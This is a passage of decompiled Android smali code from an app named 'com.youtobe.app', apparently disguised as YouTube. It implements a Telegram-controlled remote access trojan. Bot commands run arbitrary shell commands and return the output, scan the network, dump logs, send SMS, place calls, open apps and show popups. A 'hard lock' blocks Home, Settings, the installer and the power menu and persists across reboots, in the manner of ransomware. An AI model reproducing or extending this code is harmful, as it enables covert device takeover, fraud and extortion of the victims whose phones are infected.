    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 2082
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    move-object/from16 v4, v40

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->runShell(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2085
    :cond_eb5
    const-string v2, "/speedtest"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_ec8

    .line 2086
    sget-object v0, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v2, Lcom/youtobe/app/BotService$23;

    invoke-direct {v2, v1}, Lcom/youtobe/app/BotService$23;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-interface {v0, v2}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 2089
    :cond_ec8
    const-string v2, "/scan"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_eda

    .line 2090
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->networkScan()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2094
    :cond_eda
    const-string v2, "/reclog"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_efa

    .line 2095
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    move-object/from16 v3, v36

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Lcom/youtobe/app/RecLog;->dump()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2098
    :cond_efa
    const-string v2, "/terminal"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_f0a

    .line 2099
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udda5 Terminal shell ready!\nCommand chalate: /cmd <command>\nExample: /cmd ls /sdcard\n\n\u26a0\ufe0f App er nijer sandbox user hishebe chole \u2014 su/root nai.\nPython/Node lagle oi runtime installed thakte hobe (Termux alada app)"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2106
    :cond_f0a
    const-string v2, "/cmd "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_f4f

    const/4 v12, 0x5

    .line 2107
    invoke-virtual {v0, v12}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 2108
    sget-object v2, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v0, v2}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v2

    const-string v3, "su"

    invoke-virtual {v2, v3}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2
    :try_end_f27
    .catch Ljava/lang/Exception; {:try_start_e6f .. :try_end_f27} :catch_17cb

    .line 2112
    iget-object v3, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v2, :cond_f31

    .line 2109
    :try_start_f2b
    const-string v0, "\u26d4 Privilege escalation blocked"

    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2112
    :cond_f31
    new-instance v2, Ljava/lang/StringBuilder;

    move-object/from16 v4, v35

    invoke-direct {v2, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, "\n\n"

    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->runShell(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2116
    :cond_f4f
    const-string v2, "/menu"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_f5b

    .line 2117
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->sendMenu()V

    return-void

    .line 2120
    :cond_f5b
    const-string v2, "/open "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_f6f

    .line 2121
    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->doOpenApp(Ljava/lang/String;)V

    return-void

    .line 2124
    :cond_f6f
    const-string v2, "/call "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_f83

    .line 2125
    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->doCall(Ljava/lang/String;)V

    return-void

    .line 2128
    :cond_f83
    const-string v2, "/sms "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_fbd

    const/4 v12, 0x5

    .line 2129
    invoke-virtual {v0, v12}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    const/16 v2, 0x20

    .line 2130
    invoke-virtual {v0, v2}, Ljava/lang/String;->indexOf(I)I

    move-result v2

    if-lez v2, :cond_fb5

    const/4 v3, 0x0

    .line 2132
    invoke-virtual {v0, v3, v2}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v3

    const/16 v44, 0x1

    add-int/lit8 v2, v2, 0x1

    invoke-virtual {v0, v2}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v3, v0}, Lcom/youtobe/app/BotService;->doSms(Ljava/lang/String;Ljava/lang/String;)V

    return-void

    .line 2134
    :cond_fb5
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u274c Format: /sms <number> <message>"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2139
    :cond_fbd
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    move-object/from16 v4, v33

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-object/from16 v0, v32

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2020
    :cond_fd6
    :goto_fd6
    sget-object v0, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v2, Lcom/youtobe/app/BotService$22;

    invoke-direct {v2, v1}, Lcom/youtobe/app/BotService$22;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-interface {v0, v2}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 1946
    :cond_fe1
    :goto_fe1
    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v2

    const/4 v3, 0x4

    if-le v2, v3, :cond_ff0

    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v8

    .line 1947
    :cond_ff0
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1, v8}, Lcom/youtobe/app/BotService;->changeDir(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1924
    :cond_ffa
    :goto_ffa
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->runningProcesses()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1914
    :cond_1004
    :goto_1004
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->infoText()Ljava/lang/String;

    move-result-object v2

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->keyboardJson()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v0, v2, v3}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1884
    :cond_1012
    :goto_1012
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->stopVoicePlayback()V

    .line 1885
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u23f9 Voice bondho kora holo"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1875
    :cond_101d
    :goto_101d
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udd0a Voice \u2192 Phone speaker\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\nEi bot e je kono voice message / audio file pathan \u2014\nphone e sathe sathe baje jabe (volume max).\n\nKono command lagbe na \u2014 shudhu voice pathan.\n\u23f9 Bondho korte: /voicestop"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1822
    :cond_1025
    :goto_1025
    const-string v2, "Popup Message"

    invoke-virtual {v0, v2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v2

    if-eqz v2, :cond_103e

    const-string v2, "/popup"

    .line 1823
    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-nez v2, :cond_103e

    const-string v2, "/toast"

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-nez v2, :cond_103e

    goto :goto_1048

    .line 1825
    :cond_103e
    const-string v2, "(?i)^/(popup|toast)"

    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v8

    .line 1826
    :goto_1048
    invoke-virtual {v8}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_1056

    .line 1827
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udce2 POPUP MESSAGE\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\nPathan: /popup <apnar message>\nExample: /popup Meeting 10 tar age ashben\n\n\u23f1 Message pathanor por button ashbe \u2014\n3s / 5s / 10s / 30s / 1m / 5m / \u267e\n\n\u26a1 Direct time: /popup 10s <message>\n\u23f9 Bondho: /popupoff"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    :cond_1056
    const/4 v4, 0x2

    .line 1838
    invoke-virtual {v8, v11, v4}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;

    move-result-object v0

    .line 1839
    array-length v2, v0

    if-ne v2, v4, :cond_1079

    const/16 v49, 0x0

    aget-object v2, v0, v49

    const-string v3, "(?i)\\d+(ms|s|m|h)?"

    invoke-virtual {v2, v3}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_1079

    .line 1840
    aget-object v2, v0, v49

    invoke-direct {v1, v2}, Lcom/youtobe/app/BotService;->parsePopupDur(Ljava/lang/String;)J

    move-result-wide v2

    cmp-long v4, v2, v37

    if-ltz v4, :cond_1079

    const/16 v44, 0x1

    .line 1843
    aget-object v8, v0, v44

    goto :goto_107b

    :cond_1079
    const-wide/16 v2, -0x1

    :goto_107b
    cmp-long v0, v2, v37

    if-ltz v0, :cond_10a8

    .line 1847
    invoke-static {v1, v8, v2, v3}, Lcom/youtobe/app/PopupMessage;->show(Landroid/content/Context;Ljava/lang/String;J)Z

    move-result v0

    .line 1848
    iget-object v4, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v0, :cond_10a2

    .line 1850
    new-instance v0, Ljava/lang/StringBuilder;

    move-object/from16 v5, v19

    invoke-direct {v0, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1849
    invoke-direct {v1, v2, v3}, Lcom/youtobe/app/BotService;->fmtDurMs(J)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\n\ud83d\udcac "

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    goto :goto_10a4

    .line 1851
    :cond_10a2
    const-string v0, "\u274c Popup dekhate parlam na \u2014 \'Display over apps\' permission din ba Accessibility ON korun"

    .line 1848
    :goto_10a4
    invoke-virtual {v4, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1855
    :cond_10a8
    sget v0, Lcom/youtobe/app/BotService;->popupSeq:I

    const/16 v44, 0x1

    add-int/lit8 v0, v0, 0x1

    sput v0, Lcom/youtobe/app/BotService;->popupSeq:I

    invoke-static {v0}, Ljava/lang/String;->valueOf(I)Ljava/lang/String;

    move-result-object v0

    .line 1856
    sget-object v2, Lcom/youtobe/app/BotService;->PENDING_POPUPS:Ljava/util/HashMap;

    invoke-virtual {v2}, Ljava/util/HashMap;->size()I

    move-result v3

    const/16 v4, 0x1e

    if-le v3, v4, :cond_10c1

    invoke-virtual {v2}, Ljava/util/HashMap;->clear()V

    .line 1857
    :cond_10c1
    invoke-virtual {v2, v0, v8}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 1858
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    move-object/from16 v4, v18

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, "\n\n\u23f1 Koto khon dekhabe? niche button chapun"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    new-instance v4, Ljava/lang/StringBuilder;

    move-object/from16 v5, v17

    invoke-direct {v4, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v5, "\"},{\"text\":\"5s\",\"callback_data\":\"popup:5:"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v5, "\"},{\"text\":\"10s\",\"callback_data\":\"popup:10:"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v5, "\"}],[{\"text\":\"30s\",\"callback_data\":\"popup:30:"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v5, "\"},{\"text\":\"1m\",\"callback_data\":\"popup:60:"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v5, "\"},{\"text\":\"5m\",\"callback_data\":\"popup:300:"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v5, "\"}],[{\"text\":\"\u267e Jotokhon na bondho\",\"callback_data\":\"popup:0:"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v5, "\"}],[{\"text\":\"\u274c Cancel\",\"callback_data\":\"popup:-1:"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\"}]]}"

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1816
    :cond_1128
    :goto_1128
    invoke-static {}, Lcom/youtobe/app/PopupMessage;->hide()V

    .line 1817
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u23f9 Popup bondho kora holo"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1807
    :cond_1133
    :goto_1133
    invoke-static {}, Lcom/youtobe/app/LockOverlay;->isHard()Z

    move-result v0

    .line 1808
    invoke-static {v1}, Lcom/youtobe/app/LockOverlay;->unlock(Landroid/content/Context;)V

    .line 1809
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v0, :cond_1141

    const-string v0, "\ud83d\udd10 Hard Lock"

    goto :goto_1143

    :cond_1141
    const-string v0, "\ud83d\udd12 Phone Lock"

    :goto_1143
    move-object/from16 v3, v20

    invoke-virtual {v0, v3}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1782
    :cond_114d
    :goto_114d
    const-string v2, "Phone Lock"

    invoke-virtual {v0, v2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v2

    if-eqz v2, :cond_1157

    move-object v0, v8

    goto :goto_1161

    .line 1784
    :cond_1157
    const-string v2, "(?i)^/(phonelock|lockphone|devicelock|lockscreen)"

    .line 1783
    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    .line 1784
    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1785
    :goto_1161
    invoke-static {v1, v0}, Lcom/youtobe/app/LockOverlay;->lock(Landroid/content/Context;Ljava/lang/String;)Z

    move-result v2
    :try_end_1165
    .catch Ljava/lang/Exception; {:try_start_f2b .. :try_end_1165} :catch_17cb

    .line 1795
    iget-object v3, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v2, :cond_1199

    .line 1787
    :try_start_1169
    new-instance v2, Ljava/lang/StringBuilder;

    move-object/from16 v4, v21

    invoke-direct {v2, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1788
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v4

    if-eqz v4, :cond_1178

    const-string v0, "\ud83d\udd12 Ei phone ti lock kora hoyeche"

    :cond_1178
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\n\ud83d\udeab Back / Home / Recents / Status bar / Settings block kora holo.\n"

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1790
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v0

    if-eqz v0, :cond_1187

    goto :goto_1189

    .line 1791
    :cond_1187
    const-string v8, "\u26a0\ufe0f Accessibility OFF \u2014 status bar diye ber hoya jete pare!\nApp \u2192 \u267f Accessibility ON korun.\n"

    :goto_1189
    invoke-virtual {v2, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\ud83d\udd13 Unlock: /phoneunlock"

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 1787
    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1795
    :cond_1199
    const-string v0, "\u274c Lock korte parlam na \u2014 \'Display over apps\' permission nai.\nApp kholun \u2192 \ud83e\ude9f Display Over Apps \u2192 allow korun, tarpor abar /phonelock pathan."

    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1750
    :cond_119f
    :goto_119f
    const-string v2, "Hard Lock"

    invoke-virtual {v0, v2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v2

    if-eqz v2, :cond_11a9

    move-object v0, v8

    goto :goto_11b3

    .line 1753
    :cond_11a9
    const-string v2, "(?i)^/(hardlock|mobilehardlock|hardphonelock|hardlockphone)"

    .line 1751
    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    .line 1753
    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1754
    :goto_11b3
    invoke-static {v1, v0}, Lcom/youtobe/app/LockOverlay;->hardLock(Landroid/content/Context;Ljava/lang/String;)Z

    move-result v2
    :try_end_11b7
    .catch Ljava/lang/Exception; {:try_start_1169 .. :try_end_11b7} :catch_17cb

    .line 1772
    iget-object v3, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v2, :cond_11fe

    .line 1756
    :try_start_11bb
    new-instance v2, Ljava/lang/StringBuilder;

    move-object/from16 v4, v22

    invoke-direct {v2, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1757
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v4

    if-eqz v4, :cond_11ca

    const-string v0, "\ud83d\udd10 MOBILE HARD LOCK\nEi phone theke ber hoya jabe na"

    :cond_11ca
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\n\ud83d\udeab Back / Home / Recents block\n\ud83d\udeab Status bar / Notification shade block\n\ud83d\udeab Settings / Apps / Installer / Power menu block\n\ud83d\udeab Onno kono app khola jabe na\n\ud83d\udd01 Reboot korleo lock thakbe\n"

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1763
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v0

    if-eqz v0, :cond_11da

    move-object v0, v8

    goto :goto_11dc

    .line 1765
    :cond_11da
    const-string v0, "\u26a0\ufe0f Accessibility OFF \u2014 status bar theke ber hoya jete pare!\nApp \u2192 \u267f Accessibility ON korun.\n"

    :goto_11dc
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1767
    invoke-static {v1}, Lcom/youtobe/app/LockOverlay;->hasOverlay(Landroid/content/Context;)Z

    move-result v0

    if-nez v0, :cond_11ee

    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v0

    if-eqz v0, :cond_11ec

    goto :goto_11ee

    .line 1769
    :cond_11ec
    const-string v8, "\u26a0\ufe0f \'Display over apps\' permission nei \u2014 lock puro hobe na.\n"

    :cond_11ee
    :goto_11ee
    invoke-virtual {v2, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\ud83d\udd13 Unlock SHUDHU: /phoneunlock"

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 1756
    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1772
    :cond_11fe
